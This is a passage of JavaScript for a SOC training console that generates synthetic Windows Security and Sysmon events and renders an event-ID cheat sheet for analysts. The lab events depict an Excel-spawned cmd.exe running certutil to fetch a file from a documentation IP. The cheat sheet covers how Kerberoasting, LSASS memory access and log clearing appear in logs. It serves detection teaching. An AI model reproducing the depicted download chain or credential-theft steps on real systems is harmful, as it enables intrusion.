    user: "dan.kowalski", lid: "0x2f0d55", sha256: "498b5d29a925ce312f19acb11f358956a63652676e225fccfde6d12e2f8acc52" });
  proc4688("2026-11-19T09:45:00.107Z", "WS-DAN01", "dan.kowalski", "0x2f0d55", 8132, SYS32 + "cmd.exe", DAN_CMD, 7744, "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE");
  s1("2026-11-19T09:45:05.231Z", "WS-DAN01", { pid: 8204, ppid: 8132, image: SYS32 + "certutil.exe", cmd: DAN_CU, cwd: "C:\\Users\\dan.kowalski\\Documents\\",
    user: "dan.kowalski", lid: "0x2f0d55", sha256: "62648d9c55b3b9a76a78622eff80483de87075894e5db5c94b11e7439e6750b3", rule: "technique_id=T1105,technique_name=Ingress Tool Transfer" });
  proc4688("2026-11-19T09:45:05.234Z", "WS-DAN01", "dan.kowalski", "0x2f0d55", 8204, SYS32 + "certutil.exe", DAN_CU, 8132, SYS32 + "cmd.exe");
  s3("2026-11-19T09:46:00.018Z", "WS-DAN01", 8204, SYS32 + "certutil.exe", "dan.kowalski", "203.0.113.88", 80, 54020);
  s11("2026-11-19T09:46:01.442Z", "WS-DAN01", 8204, SYS32 + "certutil.exe", "CORP\\dan.kowalski", "C:\\Users\\dan.kowalski\\AppData\\Local\\Temp\\a.bin");
  s1("2026-11-19T10:30:08.115Z", "WS-ERIN01", { pid: 5530, ppid: 3870, image: SYS32 + "control.exe", cmd: "\"C:\\Windows\\system32\\control.exe\" desk.cpl",
    cwd: "C:\\Users\\erin.tanaka\\", user: "erin.tanaka", lid: "0x2c4410", sha256: hex("control", 64), parentImage: EXPLORER, parentCmd: "C:\\Windows\\Explorer.EXE" });
  s1("2026-11-19T10:30:08.402Z", "WS-ERIN01", { pid: 5592, ppid: 5530, image: SYS32 + "rundll32.exe",
    cmd: "\"C:\\Windows\\system32\\rundll32.exe\" Shell32.dll,Control_RunDLL desk.cpl", cwd: "C:\\Users\\erin.tanaka\\",
    user: "erin.tanaka", lid: "0x2c4410", sha256: hex("rundll32", 64) });
  logon("2026-11-19T11:02:30.006Z", "DC01", "WS-DAN01$", 3, { lid: "0x9c07e3", from: "WS-DAN01", port: 50877 });
  logon("2026-11-19T12:00:00.250Z", "SRV-APP01", "SYSTEM", 5, { lid: "0x3e7" });

  /* ---------------- ids, record numbers, process ids ---------------- */
  E.sort((a, b) => (a.t < b.t ? -1 : a.t > b.t ? 1 : 0));
  const recs = {};
  const RECBASE = { "DC01|Security": 1180311, "DC01|Sysmon": 402233 };
  E.forEach((e, i) => {
    e.rid = "WE-" + String(i + 1).padStart(4, "0");
    const k = e.host + "|" + (e.prov === "Sysmon" ? "Sysmon" : "Security");
    recs[k] = (recs[k] || RECBASE[k] || 20000 + (parseInt(hex(k, 4), 16) % 60000)) + 1 + (parseInt(hex(e.t, 2), 16) % 40);
    e.rec = recs[k];
    e.exec = e.prov === "Sysmon" ? [3012, 4100] : e.prov === "Eventlog" ? [1408, 5264] : [e.host === "DC01" ? 712 : 676, 1800 + (parseInt(hex(e.t, 3), 16) % 2000)];
  });

  /* ---------------- renderers ---------------- */
  const esc = (s) => String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");
  const sysTime = (t) => t.replace(/\.(\d{3})Z$/, ".$10000Z");
  function xml(e) {
    const P = PROVIDERS[e.prov]; const [ver, task, level, kw] = HEAD[e.id];
    const out = ['<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">', "  <System>",
      `    <Provider Name="${P.name}" Guid="${P.guid}" />`, `    <EventID>${e.id}</EventID>`, `    <Version>${ver}</Version>`,
      `    <Level>${level}</Level>`, `    <Task>${task}</Task>`, "    <Opcode>0</Opcode>", `    <Keywords>${kw}</Keywords>`,
      `    <TimeCreated SystemTime="${sysTime(e.t)}" />`, `    <EventRecordID>${e.rec}</EventRecordID>`, "    <Correlation />",
      `    <Execution ProcessID="${e.exec[0]}" ThreadID="${e.exec[1]}" />`, `    <Channel>${P.channel}</Channel>`,
      `    <Computer>${fqdn(e.host)}</Computer>`, e.prov === "Sysmon" ? '    <Security UserID="S-1-5-18" />' : "    <Security />", "  </System>"];
    if (e.userData) {
      out.push("  <UserData>", `    <${e.userData} xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog">`);
      for (const [k, v] of Object.entries(e.data)) out.push(`      <${k}>${esc(v)}</${k}>`);
      out.push(`    </${e.userData}>`, "  </UserData>");
    } else {
      out.push("  <EventData>");
      for (const [k, v] of Object.entries(e.data)) out.push(`    <Data Name="${k}">${esc(v)}</Data>`);
      out.push("  </EventData>");
    }
    out.push("</Event>");
    return out.join("\n");
  }
  function record(e) { // the JSON shape a log shipper might export: header fields, then every value as text
    const P = PROVIDERS[e.prov];
    return { TimeCreated: e.t, Computer: fqdn(e.host), Channel: P.channel, Provider: P.name, EventID: e.id, EventRecordID: e.rec,
      [e.userData ? "UserData" : "EventData"]: Object.assign({}, e.data) };
  }
  const json = (e) => JSON.stringify(record(e), null, 2);
  const isSysmon = (e) => e.prov === "Sysmon";
  const files = {
    security: () => E.filter((e) => !isSysmon(e)).map((e) => JSON.stringify(record(e))).join("\n") + "\n",
    sysmon: () => E.filter(isSysmon).map((e) => JSON.stringify(record(e))).join("\n") + "\n",
    sysmonXml: () => '<?xml version="1.0" encoding="utf-8"?>\n<Events>\n' + E.filter(isSysmon).map(xml).join("\n") + "\n</Events>\n",
  };

  /* one-line summary for lists */
  const LT = { 2: "interactive", 3: "network", 5: "service", 7: "unlock", 10: "remote interactive (RDP)", 11: "cached interactive" };
  function summary(e) {
    const d = e.data;
    switch (e.id) {
      case 4624: return `${d.TargetUserName} logged on, type ${d.LogonType} (${LT[d.LogonType]})${d.IpAddress !== "-" && d.IpAddress !== "127.0.0.1" ? " from " + d.IpAddress : ""}`;
      case 4625: return `failed logon for ${d.TargetUserName}, type ${d.LogonType}, sub-status ${d.SubStatus}${d.IpAddress !== "127.0.0.1" ? " from " + d.IpAddress : ""}`;
      case 4672: return `${d.SubjectUserName} received admin privileges at logon ${d.SubjectLogonId}`;
      case 4688: return `${base(d.ParentProcessName)} started ${base(d.NewProcessName)} as ${d.SubjectUserName}`;
      case 4720: return `${d.SubjectUserName} created account ${d.TargetUserName}`;
      case 4732: return `${d.SubjectUserName} added ${d.MemberName.split(",")[0].slice(3)} to ${d.TargetDomainName}\\${d.TargetUserName}`;
      case 4768: return `TGT for ${d.TargetUserName} from ${d.IpAddress.replace("::ffff:", "")}, encryption ${d.TicketEncryptionType}`;
      case 4769: return `service ticket for ${d.ServiceName} requested by ${d.TargetUserName.split("@")[0]}, encryption ${d.TicketEncryptionType}`;
      case 1102: return `the Security log was cleared by ${d.SubjectUserName}`;
      case 1: return `${base(d.ParentImage)} started ${base(d.Image)}`;
      case 3: return `${base(d.Image)} connected to ${d.DestinationIp}:${d.DestinationPort}`;
      case 10: return `${base(d.SourceImage)} opened lsass.exe with access ${d.GrantedAccess}`;
      case 11: return `${base(d.Image)} created ${d.TargetFilename}`;
      case 13: return `${base(d.Image)} set ${d.TargetObject.split("\\").slice(-2).join("\\")}`;
      default: return "";
    }
  }

  /* ---------------- the cheat sheet ---------------- */
  const IDS = [
    { id: 4624, ch: "Security", name: "An account logged on", what: "A logon session was created. One of the most common events on any Windows machine.",
      fields: "LogonType, TargetUserName, IpAddress, WorkstationName, AuthenticationPackageName, TargetLogonId, ElevatedToken",
      why: "Who logged on where, how and from which address. Type 10 to a server or a domain controller, or type 3 with NTLM from a workstation, are worth a look.",
      attack: "T1078 Valid Accounts, T1021.001 RDP", noise: "very high", pairs: "4672 (same logon ID), 4634/4647 (logoff)" },
    { id: 4625, ch: "Security", name: "An account failed to log on", what: "A logon attempt failed. Status and SubStatus say why.",
      fields: "TargetUserName, SubStatus, LogonType, IpAddress, WorkstationName",
      why: "Sprays, brute force and accounts used with a stale password. SubStatus 0xC000006A is a wrong password for a real account; 0xC0000064 is an account that does not exist.",
      attack: "T1110 Brute Force", noise: "medium", pairs: "4624 from the same source soon after" },
    { id: 4672, ch: "Security", name: "Special privileges assigned to new logon", what: "The logon that just happened holds admin-level rights such as SeDebugPrivilege.",
      fields: "SubjectUserName, SubjectLogonId, PrivilegeList",
      why: "Marks which logons are admin logons. Join it to 4624 on the logon ID.", attack: "T1078.002 Domain Accounts", noise: "high", pairs: "4624" },
    { id: 4688, ch: "Security", name: "A new process has been created", what: "A process started. The command line is only recorded when that audit setting is on.",
      fields: "NewProcessName, CommandLine, ParentProcessName, SubjectUserName, TokenElevationType",
      why: "Built into Windows, so it exists even where Sysmon is not installed. Lighter than Sysmon 1: no hashes and no process GUID.",
      attack: "T1059 Command and Scripting Interpreter", noise: "very high", pairs: "Sysmon 1" },
    { id: 4720, ch: "Security", name: "A user account was created", what: "Logged on the domain controller for domain accounts, or locally for local accounts.",
      fields: "TargetUserName, SubjectUserName, SamAccountName, UserAccountControl",
      why: "New accounts outside the joiner process, at night, or by a service account are a classic persistence step.", attack: "T1136.002 Create Domain Account", noise: "low", pairs: "4722 (enabled), 4732/4728 (added to a group)" },
    { id: 4732, ch: "Security", name: "A member was added to a security-enabled local group", what: "Someone was added to a domain-local or local group, such as Builtin\\Administrators.",
      fields: "MemberName, MemberSid, TargetUserName (the group), SubjectUserName",
      why: "Being added to Administrators is privilege escalation. 4728 is the same for global groups such as Domain Admins.", attack: "T1098 Account Manipulation", noise: "low", pairs: "4720, 4728, 4756" },
    { id: 4768, ch: "Security", name: "A Kerberos authentication ticket (TGT) was requested", what: "Logged on the domain controller when an account asks for a ticket-granting ticket: the Kerberos version of signing in.",
      fields: "TargetUserName, IpAddress, TicketEncryptionType, Status, PreAuthType",
      why: "Shows where accounts authenticate from. PreAuthType 0 means pre-authentication is off for that account, which makes it open to AS-REP roasting.",
      attack: "T1558.004 AS-REP Roasting", noise: "high", pairs: "4769, 4771 (pre-auth failed)" },
    { id: 4769, ch: "Security", name: "A Kerberos service ticket was requested", what: "Logged on the domain controller each time an account asks for a ticket to a service.",
      fields: "TargetUserName (who asked), ServiceName, TicketEncryptionType, IpAddress, Status",
      why: "Kerberoasting shape: one account asks for tickets to several user-run services within seconds, with RC4 encryption (0x17).",
      attack: "T1558.003 Kerberoasting", noise: "very high", pairs: "4768 just before" },
    { id: 1102, ch: "Security", name: "The audit log was cleared", what: "Someone cleared the Security log. The event is written into the fresh log by the Eventlog provider, inside UserData.",
      fields: "SubjectUserName, SubjectLogonId",
      why: "Almost never legitimate on a server. Forwarded copies in the SIEM survive; that is why logs leave the machine.", attack: "T1070.001 Clear Windows Event Logs", noise: "very low", pairs: "104 in the System log" },
    { id: 1, ch: "Sysmon", name: "Process creation", what: "A process started, with full command line, hashes, the parent, and GUIDs that link parent and child.",
      fields: "Image, CommandLine, ParentImage, ParentCommandLine, User, Hashes, ProcessGuid, ParentProcessGuid, OriginalFileName",
      why: "The single most useful endpoint event. Process trees, LOLBins and renamed tools all start here.", attack: "T1059, T1218 and many more", noise: "very high", pairs: "4688" },
    { id: 3, ch: "Sysmon", name: "Network connection", what: "A process made a TCP or UDP connection. Configurations usually log only some processes or ports.",
      fields: "Image, DestinationIp, DestinationPort, SourceIp, User, ProcessGuid",
      why: "Ties a connection to the exact process, so a beacon can be traced to rundll32 rather than just to the machine.", attack: "T1071 Application Layer Protocol, T1105", noise: "high", pairs: "Sysmon 22 (DNS query)" },
    { id: 10, ch: "Sysmon", name: "Process accessed", what: "One process opened a handle to another. Usually configured to watch only lsass.exe.",
      fields: "SourceImage, TargetImage, GrantedAccess, CallTrace, SourceUser",
      why: "Credential theft from LSASS. Read GrantedAccess as bits: 0x0010 (read memory) or 0x1FFFFF (everything) from an unexpected process is the signal.",
      attack: "T1003.001 LSASS Memory", noise: "medium (after tuning)", pairs: "Sysmon 1 of the source, Sysmon 11 of the dump file" },
    { id: 11, ch: "Sysmon", name: "File created", what: "A file was created or overwritten.",
      fields: "Image, TargetFilename, CreationUtcTime, User",
      why: "Payloads landing in Temp or AppData, dump files, copied databases. Sysmon 11 carries no hash; Sysmon 15 or 29 can.", attack: "T1105 Ingress Tool Transfer", noise: "high", pairs: "Sysmon 1, 3" },
    { id: 13, ch: "Sysmon", name: "Registry value set", what: "A registry value was written.",
      fields: "Image, TargetObject, Details, EventType",
      why: "Run keys, services and other autostart locations: persistence that survives a reboot.", attack: "T1547.001 Registry Run Keys", noise: "high", pairs: "Sysmon 12 (key created or deleted)" },
  ];
  const LOGON_TYPES = [[2, "Interactive", "At the keyboard (or a console session)."], [3, "Network", "A share, a remote tool or an authenticated web request. No desktop."],
    [4, "Batch", "A scheduled task."], [5, "Service", "A service starting under its account."], [7, "Unlock", "Unlocking a locked screen."],
    [8, "NetworkCleartext", "The password crossed the network in clear text (basic auth, some scripts)."],
    [9, "NewCredentials", "runas /netonly: local identity unchanged, other credentials used for the network."],
    [10, "RemoteInteractive", "Remote Desktop."], [11, "CachedInteractive", "Signed in with cached credentials, no domain controller reached."]];
  const CODES = [["0xC000006A", "4625 SubStatus", "Wrong password for an account that exists."], ["0xC0000064", "4625 SubStatus", "The account does not exist."],
    ["0xC0000234", "4625 SubStatus", "The account is locked out."], ["0xC0000072", "4625 SubStatus", "The account is disabled."],
    ["0xC000006F", "4625 SubStatus", "Logon outside the allowed hours."], ["0x12", "Kerberos encryption", "AES256: the normal modern choice."],
    ["0x11", "Kerberos encryption", "AES128."], ["0x17", "Kerberos encryption", "RC4: old, fast to crack. The Kerberoasting tell."],
    ["0x1000", "Sysmon 10 GrantedAccess", "Query limited information. Routine (antivirus, task managers)."],
    ["0x0010", "Sysmon 10 GrantedAccess bit", "Read process memory. Any mask with this bit can read secrets."],
    ["0x1410", "Sysmon 10 GrantedAccess", "Query information plus read memory. Seen from WMI and some tools; check the source."],
    ["0x1FFFFF", "Sysmon 10 GrantedAccess", "All access. Dumping tools ask for this."],
    ["%%1842 / %%1843", "4624 ElevatedToken", "Yes / No: whether the logon got an admin token."],
    ["%%1937 / %%1938", "4688 TokenElevationType", "Elevated (run as administrator) / limited."]];

  const byRid = Object.fromEntries(E.map((e) => [e.rid, e]));
  const find = (pred) => E.find(pred);
  window.SLC_WINLOG = { EVENTS: E, IDS, LOGON_TYPES, CODES, IP, xml, json, record, summary, files, byRid, find, fqdn, base };

  /* ---------------- the page ---------------- */
  window.SLC_EXTS = (window.SLC_EXTS || []).concat(function (api) {
    const { h, term, chip, state, render } = api;
    const SS = { id: "all", host: "all", sel: null, view: "xml" };

    function renderWinlogs() {
      const ids = [...new Set(E.map((e) => e.id))];
      const hosts = [...new Set(E.map((e) => e.host))].sort();
      const shown = E.filter((e) => (SS.id === "all" || e.id === Number(SS.id)) && (SS.host === "all" || e.host === SS.host));
      const sel = byRid[SS.sel] && shown.includes(byRid[SS.sel]) ? byRid[SS.sel] : shown[0];
      const pick = (rid) => { SS.sel = rid; api.logEvent("winlog:view"); render(); };
      const lessons = (window.SLC_SCRIPT_LESSONS || []).filter((L) => L.group === "Windows event logs");
      const exercises = ((window.SLC_WRITE || {}).EXERCISES || []).filter((x) => x.group === "Windows event logs");
      return h("div", { class: "page" },
        h("div", { class: "pagehead" }, h("div", null, h("h1", null, "Windows logs"),
          h("p", null, "Most SOC alerts on Windows are built on two sources: the ", term("windows-event-log", "Security event log"), " that Windows writes itself, and ", term("sysmon", "Sysmon"),
            ", which adds detail Windows leaves out. This page is a cheat sheet of the event IDs worth knowing and a browser over ", String(E.length), " synthetic events that follow the lab's story."),
          h("p", { class: "faint" }, "All events are synthetic, written for this console. Hosts, users and times match the lab tables; internal addresses are private 10.20.x.x addresses and external ones are documentation IPs. Nothing on this page runs."))),
        h("section", { class: "section" }, h("header", null, h("h2", null, "Event ID cheat sheet"),
          h("p", null, "Nine Security events and five Sysmon events that most Windows detections are built on. Event IDs only mean something together with their log: Sysmon's 1 is not the Security log's 1.")),
          h("div", { class: "idgrid" }, IDS.map((r) => h("article", { class: "panel idcard", id: "id-" + r.ch.toLowerCase() + "-" + r.id },
            h("div", { class: "idhead" }, h("span", { class: "idnum mono" }, String(r.id)), chip(r.ch === "Sysmon" ? "neutral" : "accent", r.ch), h("span", { class: "faint" }, "volume: " + r.noise)),
            h("h3", null, r.name),
            h("p", null, r.what),
            h("p", { class: "idfields" }, h("b", null, "Read: "), h("span", { class: "mono" }, r.fields)),
            h("p", null, h("b", null, "Why it matters: "), r.why),
            h("p", { class: "faint" }, h("b", null, "ATT&CK: "), r.attack, ". ", h("b", null, "Read with: "), r.pairs, "."),
            h("p", null, h("button", { type: "button", class: "linkbtn", onclick: () => { SS.id = String(r.id); SS.sel = null; render(); setTimeout(() => document.getElementById("winbrowse")?.scrollIntoView({ block: "start" }), 0); } },
              `Show the ${E.filter((e) => e.id === r.id).length} lab events`)))))),
        h("div", { class: "cards" },
          h("section", { class: "panel card" }, h("h3", null, "Logon types (4624, 4625)"), h("p", { class: "faint" }, term("logon-type", "LogonType"), " says how the account logged on."),
            h("div", { class: "scroll-x" }, h("table", { class: "data compact" }, h("thead", null, h("tr", null, h("th", null, "Type"), h("th", null, "Name"), h("th", null, "Means"))),
              h("tbody", null, LOGON_TYPES.map(([n, nm, d]) => h("tr", null, h("td", { class: "mono" }, String(n)), h("td", null, nm), h("td", null, d))))))),
          h("section", { class: "panel card" }, h("h3", null, "Codes you will meet"), h("p", { class: "faint" }, "Status codes, ", term("kerberos-encryption-type", "encryption types"), " and ", term("granted-access", "access masks"), "."),
            h("div", { class: "scroll-x" }, h("table", { class: "data compact" }, h("thead", null, h("tr", null, h("th", null, "Value"), h("th", null, "Where"), h("th", null, "Means"))),
              h("tbody", null, CODES.map(([v, w, d]) => h("tr", null, h("td", { class: "mono" }, v), h("td", null, w), h("td", null, d)))))))),
        h("section", { class: "section", id: "winbrowse" }, h("header", null, h("h2", null, "Browse the events"),
          h("p", null, "Pick an event to read it as raw XML (what Event Viewer and wevtutil show) or as the JSON a log shipper sends on.")),
          h("div", { class: "winfilters" },
            h("label", null, "Event ID ", h("select", { onchange: (e) => { SS.id = e.target.value; SS.sel = null; render(); } },
              h("option", { value: "all", selected: SS.id === "all" || null }, "All"), ids.map((i) => h("option", { value: String(i), selected: SS.id === String(i) || null }, `${i} ${IDS.find((r) => r.id === i).name}`)))),
            h("label", null, "Host ", h("select", { onchange: (e) => { SS.host = e.target.value; SS.sel = null; render(); } },
              h("option", { value: "all", selected: SS.host === "all" || null }, "All"), hosts.map((x) => h("option", { value: x, selected: SS.host === x || null }, x)))),
            h("span", { class: "faint" }, `${shown.length} of ${E.length} events`)),
          h("div", { class: "script-grid" },
            h("section", { class: "panel" }, h("ol", { class: "winlist", "aria-label": "Events, oldest first" }, shown.map((e) => h("li", null,
              h("button", { type: "button", class: "winrow" + (e === sel ? " sel" : ""), "aria-pressed": String(e === sel), onclick: () => pick(e.rid) },
                h("span", { class: "mono faint" }, e.t.slice(5, 16).replace("T", " ")), " ", h("span", { class: "mono b" }, String(e.id)), " ",
                h("span", { class: "mono" }, e.host), h("span", { class: "winsum" }, summary(e))))))),
            h("aside", { class: "panel notepanel" }, sel ? [
              h("div", { class: "blockhead" }, h("h3", null, `${sel.id} on ${sel.host}`), chip(isSysmon(sel) ? "neutral" : "accent", isSysmon(sel) ? "Sysmon" : "Security")),
              h("p", null, summary(sel)),
              h("p", { class: "faint" }, `${sel.rid}, ${sel.t}`),
              h("div", { class: "seg", role: "group", "aria-label": "Format" }, ["xml", "json"].map((v) => h("button", { type: "button", class: "btn small" + (SS.view === v ? " primary" : ""), "aria-pressed": String(SS.view === v), onclick: () => { SS.view = v; render(); } }, v.toUpperCase()))),
              h("pre", { class: "kqlbox winraw" }, SS.view === "xml" ? xml(sel) : json(sel))] : h("p", { class: "empty" }, "No events match.")))),
        h("div", { class: "cards" },
          h("section", { class: "panel card" }, h("h3", null, "Read them line by line"), h("ul", { class: "lookfor" }, lessons.map((L) => h("li", null, h("a", { href: "#/scripts/" + L.id }, L.title))))),
          h("section", { class: "panel card" }, h("h3", null, "Parse them in Python"), h("ul", { class: "lookfor" }, exercises.map((x) => h("li", null, h("a", { href: "#/write/" + x.id }, x.title)))))));
    }
    return { winlogs: renderWinlogs };
  });
})();
